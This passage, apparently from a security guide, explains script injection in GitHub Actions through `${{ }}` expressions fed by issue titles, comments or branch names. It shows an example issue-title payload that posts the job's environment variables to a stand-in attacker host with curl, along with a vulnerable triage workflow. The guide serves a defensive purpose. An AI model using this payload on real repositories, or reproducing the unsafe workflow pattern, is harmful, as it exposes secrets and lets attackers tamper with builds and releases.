GitHub replaces each expression `${{ }}` of a script **before the script runs**. The value becomes a part of the code. When this value is a text that a stranger can choose, such as the title of an issue, a comment or the name of a branch, the stranger can write commands in it.

To attack such a workflow, it is enough to open an issue or a pull request with a title like this one:

```text
"; curl -d "$(env)" https://attacker.example.com; echo "
```

The commands run in the job, with everything that the job can use. An attacker can:

- Steal the secrets that the job receives.
- Use the token of the job to push code, change releases or approve pull requests.
- Change the packages and the images that the workflow builds.

Quotes around the expression do not help, because the text can close them.

The following workflow writes the title of each new issue in its log:

```yaml
name: Triage
on:
  issues:
    types: [opened]
jobs:
  log:
    runs-on: ubuntu-latest
    steps:
      - run: echo "New issue ${{ github.event.issue.title }}"
```
